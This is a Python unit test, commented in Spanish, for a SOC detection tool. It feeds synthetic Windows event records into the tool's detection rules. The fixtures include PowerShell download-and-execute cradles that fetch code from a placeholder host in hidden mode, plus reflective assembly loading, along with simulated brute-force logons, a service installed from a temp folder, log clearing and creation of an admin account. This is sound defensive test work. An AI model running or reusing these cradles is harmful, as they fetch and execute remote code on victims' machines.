# SPDX-License-Identifier: Apache-2.0
"""Contrato del colector de Windows (collectors/windows_collect.ps1).

El colector de PowerShell exporta eventos del Registro de Windows en JSONL con
el ESQUEMA de VIGÍA-SOC. Esta prueba fija ese contrato: un JSONL con la forma
que produce el colector debe (1) validar contra el modelo y (2) disparar las
reglas correctas al pasar por la detección. Así, si alguien cambia el mapeo del
.ps1 y rompe la forma, la prueba lo detecta sin necesidad de Windows.
"""
import json
import os
import tempfile
import unittest

from vigia_soc.__main__ import load_lines
from vigia_soc.detection import detect

SIN_IOC = {'ips': set(), 'hashes': set()}

# Muestra representativa de la salida del colector (una línea JSON por evento),
# tal como la escribe collectors/windows_collect.ps1 a partir de Get-WinEvent.
MUESTRA = [
    # 5 fallos de inicio de sesión desde la misma IP (4625) -> R07
    *[{'timestamp': f'2026-12-25T10:0{i}:00Z', 'source': 'windows', 'kind': 'auth_failure',
       'host': 'PC-LAB', 'user': 'ana', 'src_ip': '203.0.113.9',
       'details': {'windows_event_id': 4625}} for i in range(5)],
    # Inicio correcto tras los fallos (4624) -> R08
    {'timestamp': '2026-12-25T10:06:00Z', 'source': 'windows', 'kind': 'auth_success',
     'host': 'PC-LAB', 'user': 'ana', 'src_ip': '203.0.113.9',
     'details': {'windows_event_id': 4624}},
    # Bloque de PowerShell ofuscado (4104) -> R22
    {'timestamp': '2026-12-25T10:07:00Z', 'source': 'windows', 'kind': 'powershell_script',
     'host': 'PC-LAB', 'process': 'powershell.exe',
     'details': {'ps_event': 4104,
                 'texto': "IEX(New-Object Net.WebClient).DownloadString('http://x/y'); [Reflection.Assembly]::Load($b)"}},
    # Servicio nuevo instalado (7045) con ruta temporal -> R20 (persistencia)
    {'timestamp': '2026-12-25T10:08:00Z', 'source': 'windows', 'kind': 'persistence',
     'host': 'PC-LAB', 'details': {'nuevo': True, 'tipo': 'servicio',
                                   'nombre': 'UpdaterSvc', 'comando': 'C:\\Users\\Public\\tmp\\s.exe',
                                   'windows_event_id': 7045}},
    # Borrado del registro de seguridad (1102) -> R25
    {'timestamp': '2026-12-25T10:09:00Z', 'source': 'windows', 'kind': 'log_cleared',
     'host': 'PC-LAB', 'details': {'registro': 'Security', 'windows_event_id': 1102}},
    # Cuenta nueva (4720) -> R23
    {'timestamp': '2026-12-25T10:10:00Z', 'source': 'windows', 'kind': 'account_change',
     'host': 'PC-LAB', 'user': 'soporte_tmp',
     'details': {'accion': 'usuario_creado', 'windows_event_id': 4720}},
    # Agregado a grupo de administradores (4732) -> R23
    {'timestamp': '2026-12-25T10:11:00Z', 'source': 'windows', 'kind': 'account_change',
     'host': 'PC-LAB', 'user': 'soporte_tmp',
     'details': {'accion': 'agregado_a_grupo', 'grupo': 'Administradores',
                 'windows_event_id': 4732}},
    # Proceso con cradle de descarga en memoria (4688) -> R21
    {'timestamp': '2026-12-25T10:12:00Z', 'source': 'windows', 'kind': 'process_start',
     'host': 'PC-LAB', 'process': 'C:\\Windows\\System32\\cmd.exe', 'user': 'ana',
     'details': {'pid': 1234, 'windows_event_id': 4688,
                 'cmdline': "powershell -nop -w hidden IEX(New-Object Net.WebClient).DownloadString('http://x/a.ps1')"}},
]


class ContratoColector(unittest.TestCase):
    def _ingerir(self):
        with tempfile.TemporaryDirectory() as d:
            ruta = os.path.join(d, 'windows.jsonl')
            with open(ruta, 'w', encoding='utf-8') as f:
                for ev in MUESTRA:
                    f.write(json.dumps(ev, ensure_ascii=False) + '\n')
            return list(load_lines(ruta))

    def test_todo_evento_valida(self):
        eventos = self._ingerir()
        self.assertEqual(len(eventos), len(MUESTRA))

    def test_dispara_las_reglas_esperadas(self):
        eventos = self._ingerir()
        reglas = {a['rule_id'] for a in detect(eventos, iocs=SIN_IOC, allowlist={})}
        for esperada in ('R07', 'R08', 'R22', 'R20', 'R25', 'R23', 'R21'):
            self.assertIn(esperada, reglas, f'el colector debería alimentar {esperada}')


if __name__ == '__main__':
    unittest.main()
